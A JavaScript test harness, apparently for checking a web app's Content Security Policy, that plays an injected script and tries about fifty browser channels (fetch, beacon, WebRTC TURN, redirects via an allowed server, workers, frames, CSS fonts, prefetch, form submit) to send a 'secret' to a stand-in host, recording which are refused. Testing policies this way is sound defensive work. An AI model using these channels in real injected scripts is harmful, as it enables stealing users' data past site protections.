// @ts-nocheck
// Runs in the page as a script that got into it. Every way out has a path of its own at EVIL, so the notes of the other side say
// which ones worked. EVIL isn't on the app's list, OK is.
window.attack = async (EVIL, OK, only) => {
  const at = (way) => `${EVIL}/${way}?secret=1`;
  const redirect = (way, status = 302) =>
    `${OK}/redirect-${status}?to=${encodeURIComponent(at(way))}`;
  const tag = (name, attributes, parent = document.body) => {
    const node = document.createElement(name);
    for (const [key, value] of Object.entries(attributes)) node.setAttribute(key, value);
    return parent.appendChild(node);
  };
  const link = (rel, more) => (way) =>
    void tag('link', { rel, href: at(way), ...more }, document.head);
  const outcome = (target, good, bad = 'onerror') =>
    new Promise((resolve, reject) => {
      target[good] = (e) => resolve(e?.data);
      target[bad] = () => reject(new Error('error'));
    });
  const xhr = (url) => {
    const request = new XMLHttpRequest();
    request.open('GET', url);
    request.send();
    return outcome(request, 'onload');
  };
  const webrtc = async (view, iceServers) => {
    const Connection = view.RTCPeerConnection ?? view.webkitRTCPeerConnection;
    if (!Connection) return 'no such API';
    const connection = new Connection({ iceServers });
    connection.createDataChannel('x');
    await connection.setLocalDescription(await connection.createOffer());
    await new Promise((r) => setTimeout(r, 800));
  };
  const { hostname } = new URL(EVIL);
  const turn = { urls: `turn:${hostname}:3478?transport=tcp`, username: 'secret', credential: 'x' };

  const ways = {
    fetch: (way) => fetch(at(way)),
    'fetch-nocors': (way) => fetch(at(way), { mode: 'no-cors', method: 'POST', body: 'x' }),
    'fetch-keepalive': (way) => fetch(at(way), { mode: 'no-cors', keepalive: true }),
    'fetch-later': (way) =>
      window.fetchLater ? void fetchLater(at(way), { activateAfter: 0 }) : 'no such API',
    xhr: (way) => xhr(at(way)),
    websocket: (way) => outcome(new WebSocket(at(way).replace(/^http/, 'ws')), 'onopen'),
    eventsource: (way) => outcome(new EventSource(at(way)), 'onopen'),
    beacon: (way) => void navigator.sendBeacon(at(way), 'x'),
    webtransport: (way) => (window.WebTransport ? new WebTransport(at(way)).ready : 'no such API'),
    'webrtc-stun': () => webrtc(window, [{ urls: `stun:${hostname}:3478` }]),
    'webrtc-turn': () => webrtc(window, [turn]),
    'webrtc-frame': () => webrtc(tag('iframe', {}).contentWindow, [turn]),

    // by way of a server that is on the list
    redirect: (way) => fetch(redirect(way)),
    'redirect-xhr': (way) => xhr(redirect(way)),
    'redirect-post': (way) => fetch(redirect(way, 307), { method: 'POST', body: 'x' }),

    // more code
    script: (way) => outcome(tag('script', { src: at(way) }), 'onload'),
    'inline-script': () => {
      const script = document.createElement('script');
      script.textContent = 'window.inline = true';
      document.body.append(script);
      if (!window.inline) throw new Error('did not run');
    },
    eval: () => (0, eval)('1'),
    import: (way) => import(at(way)),

    // workers and frames, which may have another policy than the page
    'blob-worker': (way) => {
      const code = `fetch(${JSON.stringify(at(way))}, { mode: 'no-cors' }).then(() => postMessage('OUT'), (e) => postMessage('refused: ' + e.message))`;
      return outcome(new Worker(URL.createObjectURL(new Blob([code]))), 'onmessage');
    },
    'app-worker': (way) =>
      outcome(new Worker('/worker.js#' + encodeURIComponent(at(way))), 'onmessage'),
    'empty-frame': (way) => tag('iframe', {}).contentWindow.fetch(at(way), { mode: 'no-cors' }),
    'srcdoc-frame': async (way) => {
      const frame = tag('iframe', { srcdoc: '<p>x</p>' });
      await outcome(frame, 'onload');
      return frame.contentWindow.fetch(at(way), { mode: 'no-cors' });
    },

    // what a page loads
    css: link('stylesheet'),
    'css-import': (way) => void (tag('style', {}).textContent = `@import url("${at(way)}");`),
    'css-font': (way) => {
      const face = `@font-face { font-family: evil; src: url("${at(way)}"); }`;
      tag('style', {}).textContent = `${face} .evil { font-family: evil; }`;
      tag('p', { class: 'evil' }).textContent = 'x';
    },
    'css-image': (way) => {
      tag('div', { style: `width: 9px; height: 9px; background: url("${at(way)}")` });
    },
    img: (way) => outcome(tag('img', { src: at(way) }), 'onload'),
    video: (way) => void tag('video', { src: at(way), autoplay: '', muted: '' }),
    track: (way) => {
      tag('track', { default: '', src: at(way) }, tag('video', { autoplay: '', muted: '' }));
    },
    iframe: (way) => void tag('iframe', { src: at(way) }),
    object: (way) => void tag('object', { data: at(way) }),
    embed: (way) => void tag('embed', { src: at(way) }),
    'link-prefetch': link('prefetch'),
    'link-preload': link('preload', { as: 'fetch', crossorigin: '' }),
    'link-modulepreload': link('modulepreload'),
    'link-prerender': link('prerender'),
    'link-preconnect': link('preconnect'),
    'link-manifest': link('manifest'),
    'link-icon': link('icon'),
    speculation: (way) => {
      const rules = { prefetch: [{ source: 'list', urls: [at(way)], eagerness: 'immediate' }] };
      const script = document.createElement('script');
      script.type = 'speculationrules';
      script.textContent = JSON.stringify(rules);
      document.head.append(script);
    },

    // leaving the page, or opening another one
    ping: (way) => tag('a', { href: '#x', ping: at(way) }).click(),
    form: (way) => tag('form', { action: at(way), method: 'post' }).submit(),
    'window-open': (way) => String(window.open(at(way))),
    'link-blank': (way) => tag('a', { href: at(way), target: '_blank' }).click(),
    'link-download': (way) => tag('a', { href: at(way), download: 'x' }).click(),
  };

  const said = {};
  for (const [way, go] of Object.entries(ways)) {
    if (only && !only.includes(way)) continue;
    try {
      const silence = new Promise((r) => setTimeout(r, 1500, 'no answer'));
      const answer = await Promise.race([Promise.resolve(go(way)), silence]);
      said[way] = typeof answer === 'string' ? answer : 'tried';
    } catch (e) {
      said[way] = `refused: ${String(e?.message ?? e).slice(0, 90)}`;
    }
  }
  return said;
};
